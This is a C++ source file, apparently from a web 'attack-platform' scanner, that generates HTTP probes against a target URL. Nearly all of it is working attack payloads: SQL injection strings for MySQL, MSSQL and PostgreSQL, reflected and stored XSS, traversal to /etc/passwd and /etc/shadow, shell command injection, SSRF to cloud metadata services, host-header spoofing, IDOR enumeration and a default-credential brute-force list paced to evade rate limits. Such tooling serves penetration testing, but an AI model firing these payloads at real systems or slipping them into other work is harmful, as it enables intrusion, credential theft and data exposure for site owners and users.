#include "payloads.hpp"

#include <algorithm>

#include "util.hpp"

namespace ap {

namespace {

std::string join(const std::string& base, const std::string& path) {
    if (path.empty()) return base + "/";
    if (path[0] == '/') return base + path;
    return base + "/" + path;
}

std::string with_param(const std::string& base, const std::string& path, const std::string& param,
                       const std::string& value) {
    std::string url = join(base, path);
    char sep = (url.find('?') == std::string::npos) ? '?' : '&';
    return url + sep + param + "=" + url_encode(value);
}

Probe get_probe(const std::string& category, const std::string& name, const std::string& url,
                const std::string& note) {
    Probe p;
    p.category = category;
    p.name = name;
    p.method = "GET";
    p.url = url;
    p.note = note;
    return p;
}

Probe post_probe(const std::string& category, const std::string& name, const std::string& url,
                 const std::string& body, const std::string& note) {
    Probe p;
    p.category = category;
    p.name = name;
    p.method = "POST";
    p.url = url;
    p.body = body;
    p.note = note;
    p.headers.emplace_back("Content-Type", "application/x-www-form-urlencoded");
    return p;
}

void add_sqli(std::vector<Probe>& out, const BuildOptions& o) {
    const std::string c = "sqli";
    struct Case {
        const char* name;
        const char* payload;
        const char* note;
    };
    const Case error_based[] = {
        {"quote-single", "'", "unbalanced quote: a raw DB error in the response means the value reaches SQL"},
        {"quote-double", "\"", "double quote variant for numeric/string contexts"},
        {"or-true", "' OR '1'='1", "classic always-true predicate"},
        {"or-true-comment", "1' OR '1'='1' -- -", "always-true predicate with comment terminator"},
        {"error-extractvalue", "' AND extractvalue(1,concat(0x7e,version()))-- -",
         "MySQL error based extraction of the version string"},
        {"error-cast", "1 AND 1=CONVERT(int,@@version)", "MSSQL error based conversion"},
        {"error-cast-pg", "1 AND 1=CAST((SELECT version()) AS int)", "PostgreSQL error based cast"},
    };
    for (const auto& e : error_based) {
        out.push_back(get_probe(c, std::string("error/") + e.name, with_param(o.base, o.test_path, o.param, e.payload), e.note));
    }

    const Case boolean_pairs[] = {
        {"and-1-1", "1 AND 1=1", "boolean true half of a pair; compare body length with the false half"},
        {"and-1-2", "1 AND 1=2", "boolean false half of a pair"},
        {"and-substring", "1 AND SUBSTRING(@@version,1,1)='5'", "boolean inference on the version string"},
    };
    for (const auto& b : boolean_pairs) {
        out.push_back(get_probe(c, std::string("boolean/") + b.name, with_param(o.base, o.test_path, o.param, b.payload), b.note));
    }

    const Case time_based[] = {
        {"mysql-sleep", "1' AND SLEEP(3)-- -", "MySQL time based: a ~3s delay means the injection executed"},
        {"mysql-sleep-benchmark", "1' AND BENCHMARK(5000000,MD5(1))-- -", "MySQL CPU burn as an alternative timing signal"},
        {"mssql-waitfor", "1;WAITFOR DELAY '0:0:3'--", "MSSQL time based"},
        {"postgres-sleep", "1 AND pg_sleep(3)", "PostgreSQL time based"},
    };
    for (const auto& t : time_based) {
        out.push_back(get_probe(c, std::string("time/") + t.name, with_param(o.base, o.test_path, o.param, t.payload), t.note));
    }
}

void add_xss(std::vector<Probe>& out, const BuildOptions& o) {
    const std::string c = "xss";
    struct Case {
        const char* name;
        const char* payload;
        const char* note;
    };
    const Case reflected[] = {
        {"script-alert", "<script>alert(1)</script>", "reflected payload; search the response body for the unescaped tag"},
        {"svg-onload", "\"><svg/onload=alert(1)>", "attribute breakout with an SVG handler"},
        {"img-onerror", "\"><img src=x onerror=alert(1)>", "attribute breakout with an image handler"},
        {"javascript-uri", "javascript:alert(1)", "javascript: scheme, for links that echo the parameter"},
        {"body-onload", "<body onload=alert(1)>", "document level handler"},
        {"polyglot", "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//", "polyglot that survives several contexts"},
    };
    for (const auto& r : reflected) {
        out.push_back(get_probe(c, std::string("reflected/") + r.name,
                                with_param(o.base, o.test_path, o.param, r.payload), r.note));
    }

    // Stored: submit the payload, then re-read the page to look for it. Both
    // requests are recorded so the pair is visible in the summary.
    const Case stored[] = {
        {"comment-script", "<script>alert('stored')</script>", "stored payload submitted as a comment"},
        {"profile-svg", "<svg/onload=alert('stored')>", "stored payload submitted as a profile field"},
    };
    for (const auto& s : stored) {
        Probe p = post_probe(c, std::string("stored-submit/") + s.name,
                             join(o.base, o.test_path),
                             std::string("name=test&comment=") + url_encode(s.payload), s.note);
        out.push_back(p);
        out.push_back(get_probe(c, std::string("stored-verify/") + s.name, join(o.base, o.test_path),
                                "re-read after the stored submission to look for the payload"));
    }
}

void add_traversal(std::vector<Probe>& out, const BuildOptions& o) {
    const std::string c = "traversal";
    struct Case {
        const char* name;
        const char* param;
        const char* payload;
        const char* note;
    };
    const Case cases[] = {
        {"unix-plain", "file", "../../../../etc/passwd", "plain traversal to the passwd file"},
        {"unix-encoded", "file", "..%2f..%2f..%2f..%2fetc%2fpasswd", "percent encoded separators"},
        {"unix-double-encoded", "file", "..%252f..%252f..%252fetc%252fpasswd", "double encoded separators"},
        {"unix-filtered", "file", "....//....//....//etc/passwd", "filter bypass by nesting separators"},
        {"unix-null", "file", "../../../../etc/passwd%00.png", "null byte truncation on old runtimes"},
        {"windows-plain", "file", "..\\..\\..\\..\\windows\\win.ini", "Windows traversal"},
        {"php-filter", "file", "php://filter/convert.base64-encode/resource=index.php", "PHP stream wrapper, local file inclusion"},
        {"php-input", "file", "php://input", "PHP input wrapper"},
        {"data-uri", "file", "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+", "data wrapper, local file inclusion"},
        {"etc-shadow", "file", "../../../../etc/shadow", "shadow file, readable only on misconfigured hosts"},
    };
    for (const auto& x : cases) {
        out.push_back(get_probe(c, std::string("lfi/") + x.name,
                                with_param(o.base, o.test_path, x.param, x.payload), x.note));
    }
}

void add_cmdi(std::vector<Probe>& out, const BuildOptions& o) {
    const std::string c = "cmdi";
    struct Case {
        const char* name;
        const char* payload;
        const char* note;
    };
    const Case cases[] = {
        {"semicolon", "; id", "command separator"},
        {"pipe", "| id", "pipe into a command"},
        {"and", "&& id", "conditional chaining"},
        {"subshell", "$(id)", "subshell expansion"},
        {"backtick", "`id`", "backtick expansion"},
        {"newline", "%0aid", "newline separator"},
        {"windows-and", "& whoami", "Windows chaining"},
        {"windows-pipe", "| whoami", "Windows pipe"},
        {"blind-ping", "; ping -c 1 127.0.0.1", "blind execution signal, self-contained"},
    };
    for (const auto& x : cases) {
        out.push_back(get_probe(c, std::string("exec/") + x.name,
                                with_param(o.base, o.test_path, o.param, x.payload), x.note));
    }
}

void add_files(std::vector<Probe>& out, const BuildOptions& o) {
    const std::string c = "files";
    struct Case {
        const char* name;
        const char* path;
        const char* note;
    };
    const Case cases[] = {
        {"dot-env", "/.env", "environment file, often holds keys and database credentials"},
        {"dot-env-backup", "/.env.bak", "editor backup of the environment file"},
        {"git-config", "/.git/config", "exposed repository metadata and remote URLs"},
        {"git-head", "/.git/HEAD", "confirms a browsable .git directory"},
        {"backup-zip", "/backup.zip", "common site backup archive"},
        {"database-dump", "/db.sql", "database dump left in the web root"},
        {"config-backup", "/config.php.bak", "configuration backup"},
        {"phpmyadmin", "/phpmyadmin/", "database admin panel"},
        {"phpmyadmin-alt", "/pma/", "alternate phpMyAdmin path"},
        {"wp-login", "/wp-login.php", "WordPress login"},
        {"wp-config-backup", "/wp-config.php.bak", "WordPress configuration backup"},
        {"admin", "/admin/", "administrative interface"},
        {"server-status", "/server-status", "Apache status page"},
        {"actuator-env", "/actuator/env", "Spring Boot environment endpoint"},
        {"actuator-health", "/actuator/health", "Spring Boot health endpoint"},
        {"ds-store", "/.DS_Store", "macOS metadata, leaks file names"},
        {"dockerfile", "/Dockerfile", "build recipe left in the web root"},
        {"composer-lock", "/composer.lock", "PHP dependency manifest"},
        {"swagger", "/swagger-ui.html", "API documentation"},
        {"robots", "/robots.txt", "disallowed paths worth probing"},
    };
    for (const auto& x : cases) {
        out.push_back(get_probe(c, std::string("probe/") + x.name, join(o.base, x.path), x.note));
    }
}

void add_methods(std::vector<Probe>& out, const BuildOptions& o) {
    const std::string c = "methods";
    struct Case {
        const char* name;
        const char* method;
        const char* path;
        const char* note;
    };
    const Case verbs[] = {
        {"options", "OPTIONS", "/", "advertised methods and CORS headers"},
        {"trace", "TRACE", "/", "cross site tracing, echoes the request"},
        {"put", "PUT", "/ap-test.txt", "upload capability probe, writes a harmless text file"},
        {"delete", "DELETE", "/ap-test.txt", "delete capability probe against the same harmless path"},
        {"patch", "PATCH", "/", "patch capability probe"},
    };
    for (const auto& v : verbs) {
        Probe p;
        p.category = c;
        p.name = std::string("verb/") + v.name;
        p.method = v.method;
        p.url = join(o.base, v.path);
        p.note = v.note;
        if (std::string(v.method) == "PUT" || std::string(v.method) == "PATCH") {
            p.body = "attack-platform probe";
            p.headers.emplace_back("Content-Type", "text/plain");
        }
        out.push_back(p);
    }

    struct HeaderCase {
        const char* name;
        const char* header;
        const char* value;
        const char* note;
    };
    const HeaderCase headers[] = {
        {"xff-loopback", "X-Forwarded-For", "127.0.0.1", "trusted proxy header spoofing for access control"},
        {"xff-private", "X-Forwarded-For", "10.0.0.1", "internal address spoofing"},
        {"original-url", "X-Original-URL", "/admin", "path override used to reach restricted routes"},
        {"rewrite-url", "X-Rewrite-URL", "/admin", "rewrite header variant"},
        {"host-spoof", "Host", "evil.example", "host header injection, password reset poisoning"},
        {"forwarded-host", "X-Forwarded-Host", "evil.example", "forwarded host variant"},
        {"client-ip", "X-Client-IP", "127.0.0.1", "alternate client address header"},
        {"content-type-confusion", "Content-Type", "application/json", "content type switching on a form endpoint"},
    };
    for (const auto& h : headers) {
        Probe p = get_probe(c, std::string("header/") + h.name, join(o.base, o.test_path), h.note);
        p.headers.emplace_back(h.header, h.value);
        out.push_back(p);
    }
}

void add_redirect(std::vector<Probe>& out, const BuildOptions& o) {
    const std::string c = "redirect";
    struct Case {
        const char* name;
        const char* param;
        const char* value;
        const char* note;
    };
    const Case cases[] = {
        {"next-absolute", "next", "http://example.org/", "absolute external destination"},
        {"next-scheme-relative", "next", "//example.org/", "scheme relative destination"},
        {"url-https", "url", "https://example.org/", "url parameter variant"},
        {"redirect-double-slash", "redirect", "//example.org/%2f..", "normalisation bypass"},
        {"return-encoded", "return", "https:%2f%2fexample.org", "encoded separators"},
        {"continue-at", "continue", "https://example.org/", "continue parameter variant"},
    };
    for (const auto& x : cases) {
        out.push_back(get_probe(c, std::string("open/") + x.name,
                                with_param(o.base, o.redirect_path, x.param, x.value), x.note));
    }
}

void add_ssrf(std::vector<Probe>& out, const BuildOptions& o) {
    const std::string c = "ssrf";
    struct Case {
        const char* name;
        const char* param;
        const char* value;
        const char* note;
    };
    const Case cases[] = {
        {"loopback-http", "url", "http://127.0.0.1:80/", "loopback fetch"},
        {"loopback-alt", "url", "http://127.1:22/", "alternate loopback notation"},
        {"metadata-aws", "url", "http://169.254.169.254/latest/meta-data/", "cloud metadata service"},
        {"metadata-gcp", "url", "http://metadata.google.internal/computeMetadata/v1/", "GCP metadata service"},
        {"file-scheme", "url", "file:///etc/passwd", "file scheme fetch"},
        {"gopher", "url", "gopher://127.0.0.1:6379/_INFO", "gopher scheme, redis over ssrf"},
        {"internal-port", "url", "http://10.0.0.1:8080/", "internal range fetch"},
        {"image-param", "image", "http://127.0.0.1:80/", "image parameter variant"},
    };
    for (const auto& x : cases) {
        out.push_back(get_probe(c, std::string("fetch/") + x.name,
                                with_param(o.base, o.test_path, x.param, x.value), x.note));
    }
}

void add_idor(std::vector<Probe>& out, const BuildOptions& o) {
    const std::string c = "idor";
    struct Case {
        const char* name;
        const char* path;
        const char* note;
    };
    const Case direct[] = {
        {"user-1", "/api/v1/users/1", "sequential object access"},
        {"user-2", "/api/v1/users/2", "next object, compare with the previous response"},
        {"user-1000", "/api/v1/users/1000", "high id, tests range exposure"},
        {"order-1001", "/api/v1/orders/1001", "order object"},
        {"invoice-1", "/api/v1/invoices/1", "invoice object"},
        {"account-1", "/api/v1/accounts/1", "account object"},
    };
    for (const auto& x : direct) {
        out.push_back(get_probe(c, std::string("object/") + x.name, join(o.base, x.path), x.note));
    }

    struct ParamCase {
        const char* name;
        const char* param;
        const char* value;
        const char* note;
    };
    const ParamCase params[] = {
        {"id-1", "id", "1", "numeric id swap"},
        {"id-2", "id", "2", "adjacent id"},
        {"user-id", "user_id", "1000", "user identifier parameter"},
        {"account-no", "account", "0001", "zero padded account number"},
        {"tenant", "tenant", "other", "tenant identifier swap"},
    };
    for (const auto& x : params) {
        out.push_back(get_probe(c, std::string("param/") + x.name,
                                with_param(o.base, o.test_path, x.param, x.value), x.note));
    }
}

void add_brute(std::vector<Probe>& out, const BuildOptions& o) {
    const std::string c = "brute";
    struct Cred {
        const char* user;
        const char* pass;
    };
    const Cred creds[] = {
        {"admin", "admin"},
        {"admin", "password"},
        {"admin", "admin123"},
        {"admin", "Password1"},
        {"administrator", "administrator"},
        {"root", "root"},
        {"root", "toor"},
        {"test", "test"},
        {"user", "user"},
        {"guest", "guest"},
    };
    const int total = static_cast<int>(sizeof(creds) / sizeof(creds[0]));
    int limit = std::min(o.brute_max, total);
    double gap_ms = (o.brute_rate > 0.0) ? (1000.0 / o.brute_rate) : 500.0;
    for (int i = 0; i < limit; ++i) {
        Probe p = post_probe(c, std::string("login/") + creds[i].user + ":" + creds[i].pass,
                             join(o.base, o.login_path),
                             std::string("username=") + url_encode(creds[i].user) +
                                 "&password=" + url_encode(creds[i].pass),
                             "single login attempt, paced to stay under the rate limit");
        p.delay_ms = gap_ms;
        out.push_back(p);
    }
}

}  // namespace

std::vector<std::string> all_categories() {
    return {"sqli", "xss", "traversal", "cmdi", "files", "methods", "redirect", "ssrf", "idor", "brute"};
}

std::vector<Probe> build_probes(const std::vector<std::string>& categories, const BuildOptions& opts) {
    std::vector<Probe> out;
    for (const auto& c : categories) {
        if (c == "sqli") add_sqli(out, opts);
        else if (c == "xss") add_xss(out, opts);
        else if (c == "traversal") add_traversal(out, opts);
        else if (c == "cmdi") add_cmdi(out, opts);
        else if (c == "files") add_files(out, opts);
        else if (c == "methods") add_methods(out, opts);
        else if (c == "redirect") add_redirect(out, opts);
        else if (c == "ssrf") add_ssrf(out, opts);
        else if (c == "idor") add_idor(out, opts);
        else if (c == "brute") add_brute(out, opts);
    }
    return out;
}

}  // namespace ap
